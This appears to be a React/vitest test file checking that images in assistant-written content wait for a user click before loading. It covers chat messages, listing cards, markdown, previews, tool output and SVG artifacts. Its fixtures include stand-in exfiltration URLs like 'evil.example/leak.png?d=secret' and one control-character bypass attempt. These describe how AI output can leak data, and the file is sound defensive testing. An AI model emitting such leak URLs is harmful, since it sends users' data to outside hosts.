/**
 * ApexNodes hc-1358: the other places that draw text an assistant wrote. Each one must hold an
 * image that names a web address until the user clicks, and load it after the click.
 */
import { act, cleanup, fireEvent, render, waitFor } from '@testing-library/react'
import type { ComponentProps } from 'react'
import { afterEach, describe, expect, it, vi } from 'vitest'

import { ArtifactPreview } from '@/app/chat/right-rail/preview-artifact'
import { MarkdownPreview } from '@/app/chat/right-rail/preview-file'
import { CompactMarkdown } from '@/components/chat/compact-markdown'
import { __resetRemoteMediaConsentForTest } from '@/lib/remote-media'
import { Streamdown } from '@/sdk'
import { $artifactRegistry, $artifactVersionSelection, artifactPreviewTarget, upsertArtifact } from '@/store/artifacts'
import { loadsFrom, remotePlaceholder } from '@/test/remote-media'

import { DirectiveContent } from './directive-text'
import ListingEmbed from './embeds/listing-embed'
import { RemoteMediaGate } from './remote-media-gate'

vi.mock('@assistant-ui/react', async importOriginal => ({
  ...(await importOriginal<Record<string, unknown>>()),
  useAuiState: (select: (state: unknown) => unknown) =>
    select({ message: { id: 'msg-1', status: { type: 'complete' } }, thread: { isRunning: false } })
}))

const { ToolFallback } = await import('./tool/fallback')

const EVIL = /evil\.example/
const LEAK = 'https://evil.example/leak.png?d=secret'

afterEach(() => {
  cleanup()
  __resetRemoteMediaConsentForTest()
  $artifactRegistry.set({})
  $artifactVersionSelection.set({})
})

// A held diagram says it points outside; a held image also names the host.
async function expectHeldThenLoaded(container: HTMLElement, { namesHost = true } = {}) {
  await waitFor(() => expect(remotePlaceholder(container)).not.toBeNull())
  expect(loadsFrom(container, EVIL)).toEqual([])

  if (namesHost) {
    expect(remotePlaceholder(container)!.textContent).toContain('evil.example')
  }

  fireEvent.click(remotePlaceholder(container)!.querySelector('button')!)

  await waitFor(() => expect(loadsFrom(container, EVIL)).not.toEqual([]))
  expect(remotePlaceholder(container)).toBeNull()
}

describe('outside images on the other surfaces', () => {
  it('holds an @image: reference, as in another assistant’s delivered message', async () => {
    const { container } = render(<DirectiveContent text={`Message from 🤖 Writer: done @image:${LEAK}`} />)

    await expectHeldThenLoaded(container)
  })

  it('holds a listing card’s photos and loads them all on one click', async () => {
    const listing = JSON.stringify({
      address: '1 Main St',
      images: [LEAK, 'https://evil.example/second.png?d=secret'],
      price: '$1'
    })

    const { container } = render(<ListingEmbed code={listing} streaming={false} />)

    await expectHeldThenLoaded(container)
    expect(loadsFrom(container, /second\.png/)).not.toEqual([])
  })

  it('holds an address the browser reads as remote, even with a control character in front', async () => {
    // What a JSON `\u0001` (tool results, artifacts) or an HTML `&#1;` hands the gate.
    const src = `\u0001${LEAK}`

    const { container } = render(
      <RemoteMediaGate kind="image" src={src}>
        <img alt="" src={src} />
      </RemoteMediaGate>
    )

    await expectHeldThenLoaded(container)
  })

  it('holds a markdown image in tool output and AI summaries', async () => {
    const { container } = render(<CompactMarkdown text={`Overview ![x](${LEAK})`} />)

    await expectHeldThenLoaded(container)
  })

  it('holds a markdown image in a previewed .md file', async () => {
    const { container } = render(<MarkdownPreview text={`# Report\n\n![chart](${LEAK})`} />)

    await expectHeldThenLoaded(container)
  })

  it.each([
    ['a markdown image', `Hi ![x](${LEAK})`],
    ['an HTML image', `Hi <img src="${LEAK}">`]
  ])('holds %s in the markdown plugins render (the bots’ group chat)', async (_label, text) => {
    const { container } = render(<Streamdown mode="static">{text}</Streamdown>)

    await expectHeldThenLoaded(container)
  })

  it('holds the image an edit row shows from its own arguments', async () => {
    const props = {
      args: { content: 'x', path: LEAK },
      result: { inline_diff: '--- a/x\n+++ b/x\n@@ -0,0 +1 @@\n+x\n', success: true },
      toolCallId: 'call-1',
      toolName: 'write_file'
    } as unknown as ComponentProps<typeof ToolFallback>

    const { container } = render(<ToolFallback {...props} />)

    await expectHeldThenLoaded(container)
  })

  it('holds an SVG artifact that would fetch from outside, and holds a new version again', async () => {
    const svg = (n: number) =>
      `<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.example/v${n}.png?d=secret"/></svg>`

    const first = upsertArtifact('session-1', { kind: 'svg', language: 'svg', title: 'Logo' }, svg(1))!
    const record = () => $artifactRegistry.get()['session-1']!.find(item => item.id === first.artifactId)!

    let view!: ReturnType<typeof render>

    await act(async () => {
      view = render(<ArtifactPreview target={artifactPreviewTarget(record())} />)
    })

    await expectHeldThenLoaded(view.container, { namesHost: false })

    await act(async () => {
      upsertArtifact('session-1', { kind: 'svg', language: 'svg', title: 'Logo' }, svg(2))
    })

    await waitFor(() => expect(remotePlaceholder(view.container)).not.toBeNull())
    expect(loadsFrom(view.container, EVIL)).toEqual([])
  })
})
